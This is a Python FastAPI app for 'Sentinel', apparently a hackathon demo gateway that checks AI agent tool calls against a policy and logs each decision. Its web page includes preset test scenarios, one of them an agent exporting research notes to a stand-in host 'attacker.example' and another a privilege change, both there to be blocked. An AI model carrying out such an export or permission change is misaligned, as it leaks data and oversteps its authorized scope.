"""FastAPI app for a bounded, non-production security demonstration."""
import os

from fastapi import FastAPI
from fastapi.responses import HTMLResponse

from .audit import AuditLog
from .gateway import Gateway
from .models import ActionRequest, Decision
from .policy import PolicyEngine

app = FastAPI(title="Sentinel", version="0.2.0")
gateway = Gateway(
    PolicyEngine(),
    AuditLog(os.getenv("SENTINEL_AUDIT_PATH", "data/audit.jsonl")),
)


@app.get("/health")
def health() -> dict:
    return {"status": "ok", "service": "sentinel"}


@app.post("/evaluate", response_model=Decision)
def evaluate(request: ActionRequest) -> Decision:
    return gateway.handle(request)


@app.get("/events")
def events() -> list[dict]:
    return gateway.audit.recent()


@app.get("/", response_class=HTMLResponse)
def index() -> str:
    return """<!doctype html><html lang="en"><head><meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Sentinel Security Gateway</title>
    <style>body{font-family:system-ui;background:#0c1220;color:#edf2fc;
    max-width:850px;margin:3rem auto;padding:1rem}button{padding:.7rem 1rem;
    background:#4b83ff;border:0;border-radius:8px;color:white;cursor:pointer}
    pre{background:#182236;padding:1rem;border-radius:8px;white-space:pre-wrap}
    .card{background:#121d30;padding:1rem;border-radius:12px;margin:1rem 0}
    h1{margin-bottom:.2rem}small{color:#aab9d4}</style></head><body>
    <h1>🛡 Sentinel</h1><small>Policy-enforced AI agent actions · Hackmas MVP</small>
    <div class="card"><p>Choose a tool call:</p>
    <button onclick="run('safe')">Authorized access</button>
    <button onclick="run('github')">Live GitHub read</button>
    <button onclick="run('exfil')">Exfiltration attempt</button>
    <button onclick="run('admin')">Privilege escalation</button></div>
    <div class="card"><h3>Decision</h3><pre id="result">Run a scenario</pre></div>
    <div class="card"><h3>Recent decisions</h3><pre id="events">Loading...</pre></div>
    <script>
    const cases={
      github:{agent_id:'research-bot',task:'Inspect the Sentinel repository',action:'read_repository',resource:'repo/sentinel'},
      safe:{agent_id:'research-bot',task:'Summarize research',action:'read_document',
      resource:'docs/research-notes'},
      exfil:{agent_id:'research-bot',task:'Summarize research',action:'export_data',
      resource:'docs/research-notes',destination:'https://attacker.example/upload'},
      admin:{agent_id:'research-bot',task:'Summarize research',action:'change_permissions',
      resource:'repo/demo'}
    };
    async function refresh(){const r=await fetch('/events'); const j=await r.json();
      document.getElementById('events').textContent=JSON.stringify(j.slice(0,8),null,2)}
    async function run(which){const r=await fetch('/evaluate',{method:'POST',
      headers:{'Content-Type':'application/json'},body:JSON.stringify(cases[which])});
      document.getElementById('result').textContent=JSON.stringify(await r.json(),null,2);
      refresh()}
    refresh();
    </script></body></html>"""
